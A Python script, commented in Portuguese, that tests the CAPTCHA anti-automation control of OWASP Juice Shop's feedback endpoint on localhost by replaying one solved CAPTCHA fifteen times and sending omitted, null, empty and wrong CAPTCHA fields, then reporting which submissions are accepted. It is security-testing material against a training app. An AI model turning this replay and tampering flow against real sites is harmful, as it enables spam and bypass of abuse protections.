#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (Controle Anti-Automação Multi-Vetor)
Alvo: OWASP Juice Shop (http://localhost:3000/api/Feedbacks)
Objetivo: Testar o controle anti-automação do endpoint de feedback (/api/Feedbacks) por
dois vetores distintos no estilo PTES:
  Vetor 1 (Teste de Volume / Replay): Enviar múltiplas submissões rápidas reutilizando o
          mesmo token/captchaId resolvido uma única vez para verificar se há limitação de
          volume ou invalidação de token após o primeiro uso.
  Vetor 2 (Manipulação / Omissão do Campo CAPTCHA): Testar a omissão dos campos `captcha` e
          `captchaId`, envio de valores vazios/nulos, resposta incorreta e `captchaId`
          inexistente, verificando se a API rejeita ou aceita essas variações.
Reporta os dois resultados separadamente.
"""

import time
import requests

BASE_URL = "http://localhost:3000"
CAPTCHA_ENDPOINT = f"{BASE_URL}/rest/captcha"
FEEDBACK_ENDPOINT = f"{BASE_URL}/api/Feedbacks"
TIMEOUT = 10
VOLUME_COUNT = 15


def get_single_captcha() -> tuple[int, str, str]:
    resp = requests.get(CAPTCHA_ENDPOINT, timeout=TIMEOUT)
    resp.raise_for_status()
    data = resp.json()
    return data["captchaId"], str(data["answer"]), data.get("captcha", "")


def test_vector_1_volume_and_replay():
    print("\n--- VETOR 1: Teste de Volume Rápido com Reutilização de Token CAPTCHA (Replay) ---")
    captcha_id, answer, expr = get_single_captcha()
    print(f"[Setup Vetor 1] CAPTCHA único obtido: captchaId={captcha_id}, expressão='{expr}', resposta='{answer}'")

    accepted = 0
    rejected = 0
    t0 = time.time()

    for i in range(1, VOLUME_COUNT + 1):
        payload = {
            "comment": f"Teste PTES Vetor 1 (volume + replay) #{i}",
            "rating": 2,
            "captchaId": captcha_id,
            "captcha": answer,
        }
        resp = requests.post(FEEDBACK_ENDPOINT, json=payload, timeout=TIMEOUT)
        if resp.status_code in (200, 201):
            accepted += 1
            status_str = "ACEITO (Token reutilizado sem invalidação e sem rate-limit)"
        else:
            rejected += 1
            status_str = f"REJEITADO (HTTP {resp.status_code}: {resp.text.strip()[:60]})"
        print(f"  [#{i:02d}/{VOLUME_COUNT}] captchaId={captcha_id} | HTTP {resp.status_code} | {status_str}")

    elapsed = time.time() - t0
    return {
        "total": VOLUME_COUNT,
        "accepted": accepted,
        "rejected": rejected,
        "elapsed": elapsed,
        "captcha_id": captcha_id,
    }


def test_vector_2_field_tampering():
    print("\n--- VETOR 2: Omissão e Manipulação dos Campos Relacionados ao CAPTCHA ---")
    captcha_id, answer, _ = get_single_captcha()

    cases = [
        {
            "name": "Omissão total de captcha e captchaId",
            "payload": {"comment": "PTES sem campos de captcha", "rating": 3},
        },
        {
            "name": "Omissão apenas do campo captcha (resposta)",
            "payload": {"comment": "PTES sem campo captcha", "rating": 3, "captchaId": captcha_id},
        },
        {
            "name": "Omissão apenas do campo captchaId",
            "payload": {"comment": "PTES sem captchaId", "rating": 3, "captcha": answer},
        },
        {
            "name": "Campos captcha e captchaId com valor None (null)",
            "payload": {"comment": "PTES campos nulos", "rating": 3, "captchaId": None, "captcha": None},
        },
        {
            "name": "Campo captcha vazio ('')",
            "payload": {"comment": "PTES captcha vazio", "rating": 3, "captchaId": captcha_id, "captcha": ""},
        },
        {
            "name": "Campo captcha com valor incorreto ('999999')",
            "payload": {"comment": "PTES resposta errada", "rating": 3, "captchaId": captcha_id, "captcha": "999999"},
        },
        {
            "name": "Campo captchaId negativo/inexistente (-1)",
            "payload": {"comment": "PTES captchaId invalido", "rating": 3, "captchaId": -1, "captcha": answer},
        },
    ]

    results = []
    for idx, case in enumerate(cases, start=1):
        resp = requests.post(FEEDBACK_ENDPOINT, json=case["payload"], timeout=TIMEOUT)
        accepted = resp.status_code in (200, 201)
        verdict = "FALHA CRÍTICA (Submissão ACEITA!)" if accepted else f"Rejeitado (HTTP {resp.status_code})"
        print(f"  [{idx:02d}] {case['name']:<48} -> HTTP {resp.status_code} | {verdict}")
        results.append((case["name"], resp.status_code, accepted, resp.text.strip()[:80]))

    return results


def run_ptes_captcha_test():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — PTES (Anti-Automação / CAPTCHA em /api/Feedbacks)")
    print(f"Endpoint: {FEEDBACK_ENDPOINT}")
    print("=" * 78)

    v1 = test_vector_1_volume_and_replay()
    v2 = test_vector_2_field_tampering()

    print("\n" + "=" * 78)
    print("RELATÓRIO FINAL SEPARADO POR VETOR (PTES)")
    print("=" * 78)
    print(f"[Resultado Vetor 1 — Volume e Replay de CAPTCHA]")
    print(f"  - Submissões enviadas com o MESMO captchaId ({v1['captcha_id']}): {v1['total']} em {v1['elapsed']:.2f}s")
    print(f"  - Aceitas: {v1['accepted']}/{v1['total']} | Rejeitadas: {v1['rejected']}/{v1['total']}")
    if v1["accepted"] > 1:
        print("  - Diagnóstico Vetor 1: VULNERÁVEL — O endpoint não aplica rate-limiting E permite reutilizar (replay) o mesmo CAPTCHA indefinidamente.")
    else:
        print("  - Diagnóstico Vetor 1: CONTROLADO — O endpoint invalidou o token ou bloqueou o volume.")

    print(f"\n[Resultado Vetor 2 — Omissão e Manipulação de Campos do CAPTCHA]")
    accepted_tampering = [r for r in v2 if r[2]]
    print(f"  - Variações testadas: {len(v2)} | Aceitas indevidamente: {len(accepted_tampering)} | Rejeitadas: {len(v2) - len(accepted_tampering)}")
    if accepted_tampering:
        for name, code, _, body in accepted_tampering:
            print(f"    * FALHA: '{name}' foi aceita com HTTP {code} ({body})")
    else:
        print("  - Diagnóstico Vetor 2: CONTROLADO — A API exige a presença de captchaId e resposta correspondente, rejeitando omissões ou valores errados (HTTP 401/400).")
    print("=" * 78)


if __name__ == "__main__":
    run_ptes_captcha_test()
